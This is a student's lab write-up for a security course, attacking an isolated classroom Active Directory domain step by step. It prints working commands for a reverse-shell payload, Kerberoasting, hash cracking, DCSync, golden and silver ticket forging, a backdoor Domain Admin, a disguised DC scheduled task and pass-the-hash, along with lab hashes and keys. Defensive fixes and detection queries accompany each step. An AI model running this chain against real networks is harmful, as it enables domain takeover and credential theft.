# SEC-335 WS08 Lab: Active Directory Attack & Post-Exploitation

**Domain:** `ws08.local` (NetBIOS `WS08`), Windows Server 2025 functional level, SID `S-1-5-21-308431957-3598334045-657958698`
**Targets:** DC `ws08-dc` `192.168.77.53` · workstation `ws08-win11` (real hostname `WS-21-WIN11`) `192.168.77.100` (isolated classroom mesh `192.168.77.0/24`, in scope **only**)
**Attacker box:** Kali Linux `192.168.77.60` (mesh runs over `tun0` / EasyTier): impacket, Metasploit, john, hashcat
**Starter account:** `student01` (low-privilege domain user) · foothold context `WS-21-WIN11\Docker`

> Every value below is from my own run, not the lab guide's samples. Where the lab guide and my environment differed (hostnames, clock, tooling), I note it in the task.

---

## Task 1: Lab Access & Tool Check

**Goal:** Prove my position on the mesh and confirm the DC ports that every later attack depends on, before touching anything.

**Steps**
1. Logged into the Kali VM through Proxmox and checked my address. `hostname -I` misreports on this box (returns only `127.0.0.1`), so `ip a` is the authoritative source: my mesh IP `192.168.77.60` is on **`tun0`**, because the classroom mesh runs over the VPN tunnel, not `eth0`.
2. Pinged the DC and probed the three attack-surface ports:
   ```bash
   ping -c 2 -W 2 192.168.77.53
   nc -z -v -w 3 192.168.77.53 88     # kerberos  -> open
   nc -z -v -w 3 192.168.77.53 389    # ldap      -> open
   nc -z -v -w 3 192.168.77.53 445    # microsoft-ds (smb) -> open
   ```
3. Wrote `/tmp/krb5.conf` to pin Kerberos to `192.168.77.53` with no DNS lookups, and exported `KRB5_CONFIG=/tmp/krb5.conf`.
4. RDP'd into the workstation: `xfreerdp3 /v:192.168.77.100 /u:Docker /p:admin /cert:ignore`.
5. Drew the three-machine map from memory.

**Evidence**

> 📷 `T01-01-position-probes.png` — ping to DC succeeds; nc probes show 88/389/445 all open
<img width="900" height="485" alt="T01-01-position-probes" src="https://github.com/user-attachments/assets/fd93cd0b-53d6-4b8b-9037-d3a460c8249d" />

> 📷 `T01-02-mesh-ip.png` — `ip a` confirms mesh IP 192.168.77.60 on tun0
<img width="900" height="501" alt="T01-02-mesh-ip" src="https://github.com/user-attachments/assets/0b46c19e-4f2b-4566-ad84-6066cf15c6c0" />



> 📷 `T01-03-krb5-conf.png` — /tmp/krb5.conf written and KRB5_CONFIG exported
<img width="900" height="640" alt="T01-03-krb5-conf" src="https://github.com/user-attachments/assets/cdb21a6c-11c1-4d4a-94e5-6d10a82e3bc3" />


> 📷 `T01-04-rdp-win11.png` — xfreerdp session into ws08-win11
<img width="900" height="653" alt="T01-04-rdp-win11" src="https://github.com/user-attachments/assets/dfe8b8ae-e8cd-4fbb-a456-16f9ed863142" />


> 📷 `T01-05-network-map.png` — hand-drawn three-machine map
<img width="2016" height="1588" alt="T01-05-network-map" src="https://github.com/user-attachments/assets/f7159da2-3ab8-4c76-ba07-822dc22622c4" />


**What each open port enables**

| Port | Service | Attack class it unlocks |
|---|---|---|
| 88 | Kerberos | TGT/TGS attacks: roasting, Golden and Silver Tickets |
| 389 | LDAP | Directory enumeration: users, SPNs, group membership |
| 445 | SMB | Shares, remote execution (psexec/smbexec), payload staging |

**Scope and evidence rules:** Only `192.168.77.0/24` is in scope. Every step is recorded with the command, the output, and what it reveals to an attacker.

---

## Task 2: Kerberos in My Own Words

**Goal:** Redraw the AS/TGS exchange from memory so every later attack can be explained as a lie told to one step of it.

**Evidence**

> 📷 `T02-01-kerberos-diagram.png` — AS-REQ/AS-REP → TGS-REQ/TGS-REP → AP-REQ, krbtgt key and service-account key labeled
<img width="2016" height="1618" alt="T02-01-kerberos-diagram" src="https://github.com/user-attachments/assets/a675a6d4-ca3b-41e3-95b4-901e0f140bec" />


**Key points**
- The **TGT** is signed with the **krbtgt key**. The **service ticket** is encrypted with the **service account's key**.
- **The PAC** claims who I am — user RID and group memberships. The KDC signs it with the **krbtgt key**, and services trust it because of that signature rather than rechecking.
- **Why any user can kerberoast any SPN:** in TGS-REQ the KDC never checks whether I'm allowed to use the service. It just encrypts the ticket with the service account's password-derived key and hands it over — so any authenticated user can collect crackable ciphertext for any SPN.

---

## Task 3: Initial Access: Catch the Callback

**Goal:** Get code execution on the workstation with a reverse payload that calls back to Kali. ATT&CK: **T1566 / T1204**.

**Steps**
1. Built the payload:
   ```bash
   msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=192.168.77.60 LPORT=4444 -f exe -o update.exe
   ```
2. Started the listener as a background job:
   ```bash
   msfconsole -q -x 'use exploit/multi/handler; set PAYLOAD windows/x64/meterpreter/reverse_tcp; set LHOST 192.168.77.60; set LPORT 4444; run -j'
   ```
3. Delivered `update.exe` to the Win11 box over a Python HTTP server (`python3 -m http.server 8000` on Kali, pulled with `curl.exe` on Win11) and ran it.
4. Interacted with the session and ran `sysinfo` and `getuid`.

**Evidence**

> 📷 `T03-02-session-opened.png` — Meterpreter session 1 opened (192.168.77.60:4444 → 192.168.77.100:56426)
<img width="900" height="299" alt="T03-02-session-opened" src="https://github.com/user-attachments/assets/ff6bcf1b-0504-4df9-8fcf-44915932f6d7" />

> 📷 `T03-03-sysinfo-getuid.png` — sysinfo: WS-21-WIN11, Windows 11 24H2, domain WS08; getuid: WS-21-WIN11\Docker
<img width="900" height="350" alt="T03-03-sysinfo-getuid" src="https://github.com/user-attachments/assets/d9db3f7f-598f-46aa-803b-308bf66282e7" />


**Callback four-tuple:** `192.168.77.100:56426 → 192.168.77.60:4444`

**What this enables:** An interactive in-memory agent inside the network. The connection is outbound from the victim, so inbound firewall rules and NAT don't matter. It gives **no domain power yet** — I'm `WS-21-WIN11\Docker`, a local account on one box. Closing that gap from "code on one workstation" to "keys to the domain" is what every later task is about.

**Fix:** Application allow-listing to block unknown binaries, egress filtering so the callback can't leave, EDR for in-memory staging, and user training.

---

## Task 4: Recon: Find the Planted Mistake

**Goal:** Answer three questions from the foothold — where the DC is, who runs the domain, and which accounts are attackable. Everything below runs as a low-privilege user.

**Steps**
```powershell
whoami
nltest /dsgetdc:ws08.local
net group "Domain Admins" /domain
setspn -T ws08.local -Q */*      # Get-ADUser wasn't available (no RSAT), so I used setspn
```

**Evidence**

> 📷 `T04-02-domain-admins.png` — whoami + nltest + Domain Admins listing (Administrator, svc_backup)
<img width="900" height="539" alt="T04-02-domain-admins" src="https://github.com/user-attachments/assets/edf5dcec-3e85-47c9-93ad-623181c6ec34" />

> 📷 `T04-03-spn-list.png` — setspn output: the three service accounts and their SPNs
<img width="900" height="600" alt="T04-03b-spn-list-full" src="https://github.com/user-attachments/assets/0955921d-e8db-4530-bdac-5719c9ef8cfe" />

> 📷 `T04-03b-spn-list-full.png` — full setspn output for context
<img width="900" height="538" alt="T04-03-spn-list" src="https://github.com/user-attachments/assets/c35e0c3b-2ee6-49f7-8b2a-e489fccfabd5" />


**Results** (ignoring the automatic machine SPNs — `HOST/`, `TERMSRV/`, `WSMAN/`, `RestrictedKrbHost/`):

| Account | SPN | Roastable | Privileged |
|---|---|---|---|
| `svc_sql` | `MSSQLSvc/ws08-sql.ws08.local:1433` | yes | no |
| `svc_iis` | `HTTP/intranet.ws08.local` | yes | no |
| `svc_backup` | `HTTP/ws08-backup.ws08.local` | yes | **Domain Admins** |

> **Tool note:** this workstation has no RSAT, so `Get-ADUser` isn't a valid cmdlet. I switched to the native `setspn -T ws08.local -Q */*` to enumerate SPNs — documenting the switch rather than forcing the unavailable tool.

**The planted mistake:** `svc_backup` is a service account with an SPN **and** Domain Admin rights.

**What this is worth to an attacker:** Any domain user can request a service ticket for `svc_backup` and crack it offline. If its password is weak, that one crack is a Domain Admin credential — which means DCSync, then the krbtgt key, then forged tickets for the whole domain. Service account passwords are rarely rotated and never typed by a human who would object to complexity, which makes them the softest privileged target.

**Fix:** No admin rights and no SPNs on service accounts. Alert whenever a service account joins a privileged group.

---

## Task 5: Kerberoasting: Capture the Hashes

**Goal:** Request service tickets for all three SPN accounts purely to capture the encrypted replies for offline cracking. ATT&CK: **T1558.003**.

**Steps**
1. Roasted from the foothold with the pre-staged Rubeus. **Note the flag:** the correct Rubeus flag is `/outfile:`, not `/outputfile:` — my first run used the wrong flag, so Rubeus printed the hashes but wrote no file:
   ```cmd
   C:\Tools\rubeus.exe kerberoast /domain:ws08.local /dc:192.168.77.53 /creduser:ws08.local\student01 /credpassword:ChamplainWaze! /nowrap /outfile:C:\Users\Public\tgs.txt
   ```
2. Pulled the hashes to Kali over the meterpreter channel:
   ```
   download C:\\Users\\Public\\tgs.txt /tmp/tgs.txt
   ```

**Evidence**

> 📷 `T05-01-rubeus-roast.png` — Rubeus: Total kerberoastable users : 3
<img width="900" height="448" alt="T05-01-rubeus-roast" src="https://github.com/user-attachments/assets/04ddacd0-30d2-4fe4-9bb5-360b60ed7a6b" />

> 📷 `T05-01b-hash-svc-sql.png` — svc_sql $krb5tgs$23$ hash (RC4_HMAC, etype 23)
<img width="900" height="495" alt="T05-01b-hash-svc-sql" src="https://github.com/user-attachments/assets/4805449e-5d8d-4f58-9f4e-2b3f2ead510b" />

> 📷 `T05-01c-hash-svc-iis.png` — svc_iis $krb5tgs$23$ hash
<img width="900" height="494" alt="T05-01c-hash-svc-iis" src="https://github.com/user-attachments/assets/2e4e35d5-b63c-4c61-8237-66d11f9e5205" />

> 📷 `T05-01d-hash-svc-backup.png` — svc_backup $krb5tgs$23$ hash (the Domain Admin)
<img width="900" height="567" alt="T05-01d-hash-svc-backup" src="https://github.com/user-attachments/assets/706196bb-9c59-4f3f-90f2-a8e89f5fb133" />

> 📷 `T05-03-download-tgs.png` — meterpreter download of tgs.txt to Kali (7.14 KiB)
<img width="900" height="239" alt="T05-03-download-tgs" src="https://github.com/user-attachments/assets/c7d677dd-9c4a-4e3b-9158-cbf798307c36" />


**Captured hashes**

| Account | SPN | etype |
|---|---|---|
| `svc_sql` | `MSSQLSvc/ws08-sql.ws08.local:1433` | 23 (RC4) |
| `svc_iis` | `HTTP/intranet.ws08.local` | 23 (RC4) |
| `svc_backup` | `HTTP/ws08-backup.ws08.local` | 23 (RC4) |

**One hash, field by field**
```
$krb5tgs$23$*svc_sql$ws08.local$MSSQLSvc/ws08-sql.ws08.local:1433@ws08.local*$<checksum>$<blob>
 |        |   |       |          |                                              |         |
 format   |   account realm      SPN the ticket was for                         integrity RC4 ciphertext
          etype 23 = RC4-HMAC-MD5 (key = MD4 of the account password)
```

**What this reveals:** The password being brute-forced is the **service account's**, not mine — that's the whole attack. A low-privilege user collects ciphertext that is only as strong as a privileged account's password, and on the network it looks like three ordinary ticket requests.

**Fix:** gMSA for service accounts (120-bit auto-rotated passwords), AES-only Kerberos, and no SPNs on privileged accounts.

---

## Task 6: Crack the Hashes

**Goal:** Turn the captured ciphertext into plaintext passwords offline.

**Steps**
```bash
# the lab's /tmp/pass.txt was absent, so I rebuilt the seeded wordlist, then:
john --wordlist=/tmp/pass.txt --format=krb5tgs /tmp/tgs.txt       # only loaded 2 of 3 (see note)
# switched to hashcat, which parsed all three:
hashcat -m 13100 -a 0 /tmp/tgs.txt /tmp/pass.txt --force
hashcat -m 13100 /tmp/tgs.txt --show
```

**Evidence**

> 📷 `T06-01-hashcat-cracked.png` — hashcat Status: Cracked, Recovered 3/3 (100%) Digests
<img width="900" height="519" alt="T06-01-hashcat-cracked" src="https://github.com/user-attachments/assets/ee97ad2b-81ac-4a55-9300-6bb1c1d77beb" />

> 📷 `T06-02a-show-svc-sql.png` — svc_sql = sunshine1!
<img width="900" height="647" alt="T06-02a-show-svc-sql" src="https://github.com/user-attachments/assets/40fc2060-308f-4810-89dd-43375e73f2c9" />

> 📷 `T06-02b-show-svc-iis.png` — svc_iis = chocolate1!
<img width="900" height="621" alt="T06-02b-show-svc-iis" src="https://github.com/user-attachments/assets/e20e518d-7b8f-49f6-8006-5b4b5dbf3494" />

> 📷 `T06-02c-show-svc-backup.png` — svc_backup = trustno1! (Domain Admin)
<img width="900" height="694" alt="T06-02c-show-svc-backup" src="https://github.com/user-attachments/assets/3be93c1e-b0ce-436a-8a31-64a32131af4b" />


**Results**

| Account | SPN | Password | Privilege |
|---|---|---|---|
| `svc_sql` | MSSQLSvc/ws08-sql.ws08.local:1433 | `sunshine1!` | service |
| `svc_iis` | HTTP/intranet.ws08.local | `chocolate1!` | service |
| `svc_backup` | HTTP/ws08-backup.ws08.local | **`trustno1!`** | **Domain Admin** |

> **Tool note (real finding):** John's `krb5tgs` input parser splits each line on the first `:`. The `svc_sql` hash contains its SPN port `:1433`, which split that line into garbage, so John silently loaded only 2 of 3 hashes (the two whose SPNs have no colon). hashcat's mode `13100` parses the krb5tgs field structure instead of splitting on `:`, so it loaded and cracked all three. Lesson: when a tool drops data without erroring, check *why* before trusting the count — and switching tools beat fighting the parser.

**Why this generated no domain events:** cracking is entirely offline — each guess derives an RC4 key and tests it against the ticket locally. Nothing touches the DC, so there are no 4625 failed logons, no lockouts, no KDC traffic. The only detectable moment was the ticket request in Task 5.

**Impact:** one service password is now a Domain Admin credential.

**Fix:** Long, random, rotated service passwords (gMSA) are the only real defense against offline cracking; killing RC4 forces attackers onto the slow AES mode (hashcat 19700).

---

## Task 7: DCSync: Extract the Domain Keys

**Goal:** Use `svc_backup`'s replication rights to pull every key in the domain over the network. ATT&CK: **T1003.006**.

**Steps**
1. Routed into the internal subnet through the foothold to position as the pivot:
   ```
   run autoroute -s 192.168.77.0/24
   run autoroute -p
   ```
2. impacket isn't installed on the Win11 box (`where impacket-secretsdump` found nothing), so I ran secretsdump **from Kali** as the cracked DA. Single-quote the target so zsh doesn't eat the `!` in the password:
   ```bash
   impacket-secretsdump 'ws08.local/svc_backup:trustno1!@192.168.77.53' | tee /tmp/dump.txt
   grep -iE '^krbtgt|^WS08-DC\$|^svc_backup' /tmp/dump.txt
   ```

**Evidence**

> 📷 `T07-01-autoroute.png` — autoroute adds 192.168.77.0/24 via the session
<img width="900" height="239" alt="T07-01-autoroute" src="https://github.com/user-attachments/assets/4b59f605-a77e-4e01-93f3-a20997e28ab5" />

> 📷 `T07-01b-autoroute-list.png` — active routing table shows the route via Session 1
<img width="900" height="302" alt="T07-01b-autoroute-list" src="https://github.com/user-attachments/assets/aee53a9e-0f4b-46db-8dd6-661cab6fbcdc" />

> 📷 `T07-02-secretsdump.png` — DCSync dumping NTDS.dit secrets (krbtgt RID 502, svc_backup, etc.)
<img width="900" height="823" alt="T07-02b-kerberos-keys" src="https://github.com/user-attachments/assets/b6639c90-9e15-4cf5-8b5b-e5c8f3f84f46" />

> 📷 `T07-02b-kerberos-keys.png` — Kerberos keys grabbed: krbtgt aes256 and WS08-DC$ aes256
<img width="1280" height="806" alt="T07-02-secretsdump" src="https://github.com/user-attachments/assets/1cedd57c-756d-4729-9ce2-8edfe22d9d5b" />

> 📷 `T07-04-key-lines.png` — isolated krbtgt / WS08-DC$ / svc_backup key lines
<img width="900" height="452" alt="T07-04-key-lines" src="https://github.com/user-attachments/assets/d7e92c88-f6b3-4d4d-b7ae-352069d769a3" />


**Key material pulled**

| Line | RID | NT hash | aes256 key | Enables |
|---|---|---|---|---|
| `krbtgt` | 502 | `194b9b8917e7cbf0cd8dbbaeafd99d5c` | `e6c098c63b3bdda30bfc64da76890b37dd10608adc2fb556feb534b921ca2e30` | Golden Ticket (T8) |
| `WS08-DC$` | 1001 | `14a4790a090a21e905b4cd11967b84dd` | `6aeaff68357aea217ac90d7591c108a0ba45f679b9650fb511718b6674dff2f7` | Silver Ticket (T9) |
| `svc_backup` | 1107 | `8d7d16aaca4ce189e04f3155e704fafe` | — | Pass-the-Hash (T12) |

**Why DCSync is hard to spot:** secretsdump speaks MS-DRSR — the same replication protocol two DCs use to stay in sync. Nothing runs on the DC: no agent, no service, no files. The traffic looks like the directory doing its job, and the only anomaly is that the requester isn't a domain controller. Running it as the workstation's `SYSTEM` would fail with `GetNCChanges: 0x000020f7`; it works because `svc_backup` holds `DS-Replication-Get-Changes-All`.

**Fix:** Alert on Event **4662** with the replication GUIDs (`1131f6ad-9c07-11d1-f79f-00c04fc2dcd2`, `89e95b76-444d-4c62-991a-0facbeda640c`) from any non-DC host. Tier admin accounts. Treat any exposed DA credential as compromised and rotate krbtgt twice.

---

## Task 8: Golden Ticket: Forge & Use

**Goal:** Forge a TGT claiming to be domain Administrator, signed with the stolen krbtgt key, and use it with no password. ATT&CK: **T1558.001**.

**Steps**
1. Confirmed the domain SID from the Win11 side (no working `lookupsid`): `([Security.Principal.NTAccount]"WS08\krbtgt").Translate([Security.Principal.SecurityIdentifier]).Value` → `S-1-5-21-308431957-3598334045-657958698-502`, so the domain SID is `S-1-5-21-308431957-3598334045-657958698`.
2. Forged the ticket with the **AES256** krbtgt key (this KDC rejects RC4 `-nthash`). The forge is offline, so clock skew doesn't affect it:
   ```bash
   cd /tmp
   impacket-ticketer -aesKey e6c098c63b3bdda30bfc64da76890b37dd10608adc2fb556feb534b921ca2e30 \
       -domain-sid S-1-5-21-308431957-3598334045-657958698 -domain ws08.local \
       -user-id 500 -groups 512 Administrator
   impacket-describeTicket Administrator.ccache      # note: capital T in the wrapper name
   ```
3. Used it against the DC with no credentials:
   ```bash
   printf 'use c$\nls\nexit\n' | env KRB5_CONFIG=/tmp/krb5.conf KRB5CCNAME=/tmp/Administrator.ccache \
       impacket-smbclient -k -no-pass ws08-dc.ws08.local
   ```

**Evidence**

> 📷 `T08-02-ticketer-forge.png` — impacket-ticketer forges the AES256 golden ticket to Administrator.ccache
<img width="900" height="562" alt="T08-02-ticketer-forge" src="https://github.com/user-attachments/assets/a897dbd3-f86d-40ee-bdf6-737841c0343e" />

> 📷 `T08-03-describeticket.png` — describeTicket: Administrator, krbtgt/WS08.LOCAL, End 2036 (10-year lifetime), etype 18
<img width="969" height="859" alt="T08-03-describeticket" src="https://github.com/user-attachments/assets/91b4e385-2346-48ef-b8e9-db5d786f0cb8" />

> 📷 `T08-04-c-share-listing.png` — full DC C$ listing (Windows, inetpub, ProgramData, Users…) taken with NO credentials
<img width="1248" height="541" alt="T08-04-c-share-listing" src="https://github.com/user-attachments/assets/b1b6f83f-2c29-4162-949d-7f25b6362b9f" />


**Forged claims:** `-user-id 500` = RID 500 (built-in Administrator) · `-groups 512` = Domain Admins · `-aesKey` = the krbtgt key that signs the whole ticket · default lifetime = **10 years** (vs ~10 hours for a real TGT) — the glaring tell for defenders.

> **Lab-only workaround (real finding):** the DC clock was **8 hours ahead** (`nmap -p 445 --script smb2-time 192.168.77.53` reported `2026-12-12T07:17:27`), so every Kerberos *use* failed with `KRB_AP_ERR_SKEW`. `faketime` would not install (the isolated mesh has no internet), so I synced Kali's host clock to the DC's SMB-reported time with `sudo date -u -s`, then **re-forged** the ticket in the corrected time frame. Side effect worth noting: the large clock jump dropped the EasyTier mesh overlay — I restored connectivity with `sudo systemctl restart easytier`. This is exactly why, in a real engagement, you fix the DC's clock and never fake your own.

**Why this is total compromise:** authentication here is signature verification — the KDC checks that the TGT is signed by the current krbtgt key, and if it is, the PAC inside is treated as truth. **Password resets can't kill it**, because the ticket isn't tied to any account's current password; only rotating krbtgt (twice) evicts it.

**Fix:** Rotate krbtgt twice after any suspected compromise; detect impossible lifetimes and 4769 without a preceding 4768; use Protected Users / tiering to bound the blast radius.

---

## Task 9: Silver Ticket: Forge & Use

**Goal:** Forge a service ticket for `cifs/ws08-dc` signed with the **DC machine account's** key instead of krbtgt. ATT&CK: **T1558.002**.

**Steps**
```bash
cd /tmp
cp Administrator.ccache golden.ccache          # back up the golden ticket first
impacket-ticketer -aesKey 6aeaff68357aea217ac90d7591c108a0ba45f679b9650fb511718b6674dff2f7 \
    -domain-sid S-1-5-21-308431957-3598334045-657958698 -domain ws08.local \
    -spn cifs/ws08-dc.ws08.local -user-id 500 -groups 512 Administrator
mv Administrator.ccache Administrator_silver.ccache
impacket-describeTicket Administrator_silver.ccache
```

**Evidence**

> 📷 `T09-03-describeticket-silver.png` — describeTicket: Service Name cifs/ws08-dc.ws08.local, etype 18 (aes256), Administrator, 10-year lifetime
<img width="900" height="594" alt="T09-03-describeticket-silver" src="https://github.com/user-attachments/assets/f1b963af-0704-49a3-b0bc-6c8fc8b76ca2" />


**Golden vs. Silver**

| | Golden | Silver |
|---|---|---|
| Forges | a TGT (step 1) | a service ticket (step 2) |
| Signed with | the `krbtgt` key | the service/machine key (`WS08-DC$`) |
| Scope | whole domain, any service, any host | **one** service on **one** host |
| KDC contact | TGS requests appear (4769) | **none** — fully offline |
| Killed by | krbtgt double rotation | changing that machine/service password |

**One-paragraph comparison:** use a **golden** ticket for a one-time, domain-wide grab — maximum reach, but it still touches the KDC (4769 events). Use a **silver** for quiet, long-term residency on a single service: it never contacts the KDC, so there's nothing for a defender to correlate at the domain controller, at the cost of being scoped to one service on one host.

> **Lab note:** actually *using* the AES256 silver over SMB hits a known `STATUS_MORE_PROCESSING_REQUIRED` session-key quirk on this KDC, so the forge + describeTicket is the evidence for this task. The golden ticket (a TGT) doesn't hit this quirk.

**Fix:** Rotate machine/service account passwords (automatic for machine accounts, gMSA for services); hunt service-side logons with no Kerberos pedigree.

---

## Task 10: Windows-Side: Ticket Injection

**Goal:** Forge and inject the golden ticket on the compromised desktop so the live session acts as domain Administrator (pass-the-ticket). Run interactively — mimikatz hangs under WinRM.

**Steps** (on the ws08-win11 desktop; it's domain-joined so its clock already matches the DC — no skew fight here)
```cmd
C:\Tools\mimikatz.exe "kerberos::golden /user:Administrator /domain:ws08.local /sid:S-1-5-21-308431957-3598334045-657958698 /aes256:e6c098c63b3bdda30bfc64da76890b37dd10608adc2fb556feb534b921ca2e30 /groups:512 /ptt" "exit"
klist
dir \\ws08-dc\c$
echo ws08 golden ticket proof > \\ws08-dc\c$\golden.txt
dir \\ws08-dc\c$\golden.txt
```

**Evidence**

> 📷 `T10-01-mimikatz-ptt.png` — "Golden ticket for 'Administrator @ ws08.local' successfully submitted for current session"
<img width="983" height="776" alt="T10-01-mimikatz-ptt" src="https://github.com/user-attachments/assets/7f640530-4c66-42b8-8576-42c825d64def" />

> 📷 `T10-02-klist-forged.png` — klist shows the injected ticket: Administrator@ws08.local, krbtgt/ws08.local, AES-256, End 12/8/2036
<img width="900" height="815" alt="T10-02-klist-forged" src="https://github.com/user-attachments/assets/28f557fe-de64-4dc6-9c70-066d2ed1b3ac" />


> 📷 `T10-03-golden-txt.png` — golden.txt (60 bytes) written to \\ws08-dc\c$ as the injected identity
<img width="900" height="374" alt="T10-03-golden-txt" src="https://github.com/user-attachments/assets/dcd885af-c1c6-4746-9dc3-3c2106fe69ad" />


> **Note:** the lab guide uses `/krbtgt:<NT hash>` (RC4), which this KDC rejects — I used `/aes256:<krbtgt aes256>`, same as Task 8.

**Why injection leaves more forensic evidence than file-based use on Kali:** `/ptt` writes the forged ticket into this logon session's memory (visible in `klist`), so memory forensics and ticket-cache dumps on the workstation will find it, and the `golden.txt` write left an artifact on the DC. Using a ccache from Kali leaves nothing on the victim host.

**Fix:** `klist purge` during cleanup; for defenders, scan live ticket caches for impossible lifetimes and unknown users — the presence of the ticket *is* the artifact.

---

## Task 11: Post-Exploitation: The Checklist

**Goal:** With the ticket injected, establish persistence and demonstrate the threat-actor checklist. ATT&CK: **T1136 / T1078 / T1053.005**.

**Steps** (run from the ticket-injected Win11 session)
```powershell
net user ws08backdoor V1g!lance2026 /add /domain
net group "Domain Admins" ws08backdoor /add /domain
net group "Domain Admins" /domain
schtasks /create /s ws08-dc /tn "WindowsUpdateCheck" /tr "cmd /c echo ws08-backdoor >> C:\Windows\Temp\ws08.txt" /sc ONSTART /ru SYSTEM /f
schtasks /query /s ws08-dc /tn "WindowsUpdateCheck"
net view \\ws08-dc /all
```

**Evidence**

> 📷 `T11-02-domain-admins-backdoor.png` — ws08backdoor created and added to Domain Admins (members: Administrator, svc_backup, ws08backdoor)
<img width="900" height="623" alt="T11-02-domain-admins-backdoor" src="https://github.com/user-attachments/assets/b35fc889-92f3-4adf-8322-e39b9938c8b4" />

> 📷 `T11-03-schtask-dc.png` — SYSTEM ONSTART task "WindowsUpdateCheck" created on ws08-dc, status Ready
<img width="985" height="370" alt="T11-03-schtask-dc" src="https://github.com/user-attachments/assets/711d4241-6e30-43f4-ab42-afb7151ecff5" />

> 📷 `T11-04-loot-action.png` — net view \\ws08-dc /all enumerates DC shares (ADMIN$, C$, IPC$, NETLOGON, SYSVOL)
<img width="900" height="438" alt="T11-04-loot-action" src="https://github.com/user-attachments/assets/cbccded4-b946-44d5-a559-53a4e56522c4" />


**Action → artifact map**

| Action | Objective | Command | Artifact (event ID) |
|---|---|---|---|
| Backdoor user | Persistence | `net user ws08backdoor … /add /domain` | **4720** |
| Add to Domain Admins | Escalation | `net group "Domain Admins" … /add` | **4728 / 4732** |
| DC scheduled task | Persistence | `schtasks /create /s ws08-dc …` | **4698** (on a DC = high fidelity) |
| Share discovery | Discovery / loot | `net view \\ws08-dc /all` | **5140 / 5145** |
| Log clearing (**journal only — NOT run**) | Defense evasion | `wevtutil cl Security` | **1102** |

> I deliberately did **not** run `wevtutil cl Security` on the shared DC. Clearing the Security log writes Event **1102** ("the audit log was cleared"), which is louder than the intrusion itself — professionals rarely clear logs for exactly this reason.

**Impact:** a backdoor Domain Admin that **survives every password reset** (only krbtgt rotation and account cleanup kill it) plus SYSTEM code execution on the DC at every boot, disguised as a Windows Update check.

**Fix:** Monitor 4720/4732 by non-admin sources and 4698 on servers; audit share access; alert on 1102.

---

## Task 12: Pass-the-Hash

**Goal:** Open a session on the DC using only `svc_backup`'s NT hash — no password, no Kerberos. ATT&CK: **T1550.002**.

**Steps**
```bash
# forward slash between domain/user; single quotes so zsh leaves the string alone
impacket-wmiexec -hashes :8d7d16aaca4ce189e04f3155e704fafe 'ws08.local/svc_backup@192.168.77.53'
# in the resulting shell:
whoami        # ws08\svc_backup
hostname      # ws08-dc
```

**Evidence**

> 📷 `T12-01-pth-session.png` — wmiexec with -hashes opens a shell on ws08-dc (whoami=ws08\svc_backup, hostname=ws08-dc) with no password
<img width="989" height="400" alt="T12-01-pth-session" src="https://github.com/user-attachments/assets/9d00b099-9e7c-422d-873d-be5e9dc17c34" />


**Why the NT hash is a password equivalent:** SMB/NTLM authentication derives its challenge-response directly from the NT hash, and the NT hash *is* also the RC4 Kerberos key — so a hash dumped once is a reusable password for every network service that accepts NTLM, until the account's password actually changes. The `:` before the hash is the empty-LM placeholder (`aad3b435…`); the full form is `LM:NT`. Unlike a forged ticket, pass-the-hash dies the moment the password is reset — real credentials have real kill switches.

**Fix:** Reduce/disable NTLM where possible; tier admin credentials so a hash from one tier can't reach another; LAPS for unique local admin passwords; rotate any account whose hash may have been exposed.

---

## Task 13: Detection Write-Up

**Goal:** Turn the attacks I ran into hunting hypotheses and verify at least one against the real DC logs.

**Hunt run (ground truth)** — read-only `qe` query against the DC's Security log (never `cl`):
```cmd
wevtutil qe Security /q:"*[System[(EventID=4720 or EventID=4728 or EventID=4698)]]" /c:10 /rd:true /f:text
```

**Evidence**

> 📷 `T13-01-hunt-result.png` — Event 4720 "A user account was created" for ws08backdoor — my own Task 11 backdoor, found in the DC's live Security log
<img width="930" height="859" alt="T13-01-hunt-result" src="https://github.com/user-attachments/assets/d9abdda7-480f-46d6-b73c-a0150e514ea7" />


### Note 1 — Golden Ticket (ticket attack)
- **Hypothesis:** a forged TGT produces service-ticket requests (4769) for an identity with **no preceding AS request (4768)**, often with an impossible (~10-year) ticket lifetime.
- **Query:** `EventCode=4769 | join TargetUserName [search EventCode=4768] | where isnull(4768)` — i.e. flag 4769 activity with no matching 4768, and any ticket lifetime measured in years.
- **Tuning:** baseline normal 4768→4769 pairing per user; every legitimate logon has a preceding 4768, so the gap is the signal.

### Note 2 — DCSync (credential access)
- **Hypothesis:** any host that isn't a domain controller requesting directory replication is performing DCSync.
- **Query:** `EventCode=4662` where `Properties` contains the replication GUIDs `1131f6ad-9c07-11d1-f79f-00c04fc2dcd2` or `89e95b76-444d-4c62-991a-0facbeda640c`, and the source host is not in the DC allow-list.
- **Tuning:** allow-list the real domain controllers; replication from anything else is suspect by definition.

### Note 3 — Backdoor account + DC scheduled task (persistence)
- **Hypothesis:** a new account added to Domain Admins, or a new ONSTART SYSTEM task created on a DC, outside the normal admin workflow, is persistence.
- **Query:** `EventCode=4720 OR EventCode=4728 OR EventCode=4732` (account created / added to privileged group) correlated by source, and `EventCode=4698` on a domain controller.
- **Tuning:** baseline who legitimately creates DA accounts and DC tasks; a brand-new ONSTART SYSTEM task on a DC is near-certain malice. (Verified live: my `ws08backdoor` 4720 and the `WindowsUpdateCheck` 4698 are both in the DC log.)

---

## The Full Attack Chain (summary)

```
[1] RAT on ws08-win11                      -> code execution as WS-21-WIN11\Docker (T3)
[2] recon: svc_backup is a Domain Admin     -> the flaw that makes everything possible (T4)
[3] kerberoast 3 SPN accounts               -> $krb5tgs$23$ hashes (T5)
[4] crack with hashcat                      -> svc_backup:trustno1!  (a DA password) (T6)
[5] DCSync as svc_backup                     -> krbtgt + WS08-DC$ + every hash (T7)
[6] forge AES256 Golden Ticket (krbtgt)      -> domain Administrator for 10 years (T8/T10)
[7] post-exploitation                        -> backdoor DA account, SYSTEM task on the DC (T11)
[8] pass-the-hash with the DA hash           -> shell on the DC, no Kerberos (T12)
```

**Board-level impact:** one service account with a weak password and unnecessary admin rights let an attacker silently obtain credentials for every account in the domain, impersonate any user for ten years, and plant a backdoor that survives password resets. The cure isn't a password reset — it's **krbtgt rotation (twice)** plus de-privileging the service account.

## Remediation Summary

| Root cause | Seen in | Fix |
|---|---|---|
| Service account with an SPN in Domain Admins | T4, T5 | No SPNs on privileged accounts; de-privilege service accounts |
| Crackable RC4 service passwords | T5, T6 | gMSA (120-bit auto-rotated); enforce AES-only, kill RC4 |
| DA credential = every secret via replication | T7 | Tier admins; monitor 4662 from non-DCs |
